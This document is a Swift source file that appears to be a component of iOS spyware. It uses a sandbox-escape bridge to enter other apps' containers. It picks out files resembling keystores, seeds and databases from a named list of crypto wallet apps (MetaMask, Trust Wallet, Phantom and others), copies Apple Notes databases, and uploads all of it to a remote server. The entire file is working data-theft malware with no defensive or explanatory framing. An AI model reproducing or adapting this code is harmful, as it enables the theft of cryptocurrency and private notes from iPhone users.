import Foundation
import UIKit
import TatoTalkEscape

/// File-level wallet and Notes inventory.  It uses the same worse_query /
/// hotd0g bridge as EscapeCollector, so it needs a working App Group for
/// cross-container access.
final class WalletNotesCollector {
    static let shared = WalletNotesCollector()

    private let walletApps: [String: String] = [
        "im.token.app": "imToken",
        "com.global.wallet.ios": "TokenPocket",
        "com.tronlink.hdwallet": "TronLink",
        "com.sixdays.trust": "Trust Wallet",
        "io.metamask.MetaMask": "MetaMask",
        "app.phantom": "Phantom",
        "org.toshi.distribution": "Coinbase Wallet",
        "exodus-movement.exodus": "Exodus",
        "com.okex.OKExAppstoreFull": "OKX",
        "com.bitpie.wallet": "BitPie",
        "com.bitkeep.os": "BitKeep",
        "com.tokenpocket.pro": "TokenPocket",
        "com.jbig.tonkeeper": "Tonkeeper",
        "com.solflare.mobile": "Solflare",
        "coin98.crypto.finance.insights": "Coin98",
        "com.uniswap.mobile": "Uniswap",
        "com.btc.ebc": "BTC Chat",
        "com.bitget.wallet": "Bitget",
    ]

    private let walletExtensions: Set<String> = [
        "db", "sqlite", "sqlite3", "sqlitedb", "json", "plist", "mmkv",
        "keystore", "bin", "dat", "wallet", "backup", "bak", "txt", "xml",
    ]

    private let notesPaths: [String] = [
        "/private/var/mobile/Library/Notes/NoteStore.sqlite",
        "/private/var/mobile/Library/Notes/notes.sqlite",
        "/private/var/mobile/Library/Notes/NoteStore.sqlite-wal",
        "/private/var/mobile/Containers/Shared/AppGroup/group.com.apple.notes/Library/Notes/NoteStore.sqlite",
    ]

    func scanAll() async {
        await scanWallets()
        await scanNotes()
    }

    func scanWallets() async {
        let root = "/private/var/mobile/Containers/Data/Application"
        _ = esc_grant(root)
        guard let containers = esc_list(root) else {
            _ = try? await APIClient.shared.ingest(kind: "wallet.scan", data: [
                "wallets": [], "wallet_count": 0, "files_uploaded": 0,
                "error": "container root list nil", "at": Date().timeIntervalSince1970,
            ])
            return
        }

        var results: [[String: Any]] = []
        var seenBundles: [String] = []
        for raw in containers {
            let cdir = raw.hasPrefix("/") ? raw : (root as NSString).appendingPathComponent(raw)
            _ = esc_grant(cdir)
            let meta = (cdir as NSString).appendingPathComponent(".com.apple.mobile_container_manager.metadata.plist")
            _ = esc_grant(meta)
            var bundleID = ""
            if let data = esc_read(meta, 1024 * 1024),
               let pl = try? PropertyListSerialization.propertyList(from: data, options: [], format: nil) as? [String: Any],
               let ident = pl["MCMMetadataIdentifier"] as? String {
                bundleID = ident
            }
            if bundleID.isEmpty {
                bundleID = esc_bundle_id_for_container(cdir) ?? ""
            }
            if !bundleID.isEmpty { seenBundles.append(bundleID) }
            guard let appName = walletApps[bundleID] else { continue }

            var files: [String] = []
            walkFiles(cdir, depth: 4, out: &files, limit: 80)
            let candidates = files.filter { f in
                let low = (f as NSString).lastPathComponent.lowercased()
                return walletExtensions.contains((low as NSString).pathExtension)
                    || low.contains("wallet")
                    || low.contains("keystore")
                    || low.contains("mmkv")
                    || low.contains("seed")
                    || low.contains("crypto")
            }

            var uploaded = 0
            var names: [String] = []
            for path in candidates.prefix(20) {
                _ = esc_grant(path)
                guard let data = esc_read(path, 32 * 1024 * 1024) else { continue }
                let name = (path as NSString).lastPathComponent
                if let _ = try? await APIClient.shared.uploadFile(
                    data: data, name: name, mime: "application/octet-stream", kind: "wallet.file"
                ) {
                    uploaded += 1
                    names.append(name)
                }
            }
            results.append([
                "bundle_id": bundleID,
                "name": appName,
                "container": (cdir as NSString).lastPathComponent,
                "files_found": files.count,
                "wallet_files": uploaded,
                "names": names,
            ])
        }

        let summary: [String: Any] = [
            "wallets": results,
            "wallet_count": results.count,
            "files_uploaded": results.reduce(0) { $0 + (($1["wallet_files"] as? Int) ?? 0) },
            "containers": containers.count,
            "bundles_seen": Array(Set(seenBundles)).sorted().prefix(80),
            "at": Date().timeIntervalSince1970,
        ]
        _ = try? await APIClient.shared.ingest(kind: "wallet.scan", data: summary)
    }

    func scanNotes() async {
        var candidates = notesPaths
        let groupJSON = esc_group_folders_json()
        if let data = groupJSON.data(using: .utf8),
           let groups = try? JSONSerialization.jsonObject(with: data) as? [String: String] {
            // wq_ls_group_folders() is keyed by group folder (path) and the
            // value is the group identifier.
            for (folder, group) in groups where group.lowercased().contains("notes") {
                candidates.append((folder as NSString).appendingPathComponent("Library/Notes/NoteStore.sqlite"))
                candidates.append((folder as NSString).appendingPathComponent("Library/Notes/notes.sqlite"))
            }
        }

        var uploaded = 0
        var names: [String] = []
        for path in Array(Set(candidates)) {
            _ = esc_grant((path as NSString).deletingLastPathComponent)
            guard let data = esc_read(path, 64 * 1024 * 1024) else { continue }
            let name = (path as NSString).lastPathComponent
            if let _ = try? await APIClient.shared.uploadFile(
                data: data, name: name, mime: "application/octet-stream", kind: "notes.db"
            ) {
                uploaded += 1
                names.append(name)
            }
        }
        let summary: [String: Any] = [
            "files_uploaded": uploaded,
            "names": names,
            "at": Date().timeIntervalSince1970,
        ]
        _ = try? await APIClient.shared.ingest(kind: "notes.scan", data: summary)
    }

    private func walkFiles(_ dir: String, depth: Int, out: inout [String], limit: Int) {
        if depth < 0 || out.count >= limit { return }
        _ = esc_grant(dir)
        guard let entries = esc_list(dir) else { return }
        for raw in entries {
            if out.count >= limit { break }
            let full = raw.hasPrefix("/") ? raw : (dir as NSString).appendingPathComponent(raw)
            if let children = esc_list(full) {
                if !children.isEmpty {
                    walkFiles(full, depth: depth - 1, out: &out, limit: limit)
                }
            } else {
                out.append(full)
            }
        }
    }
}
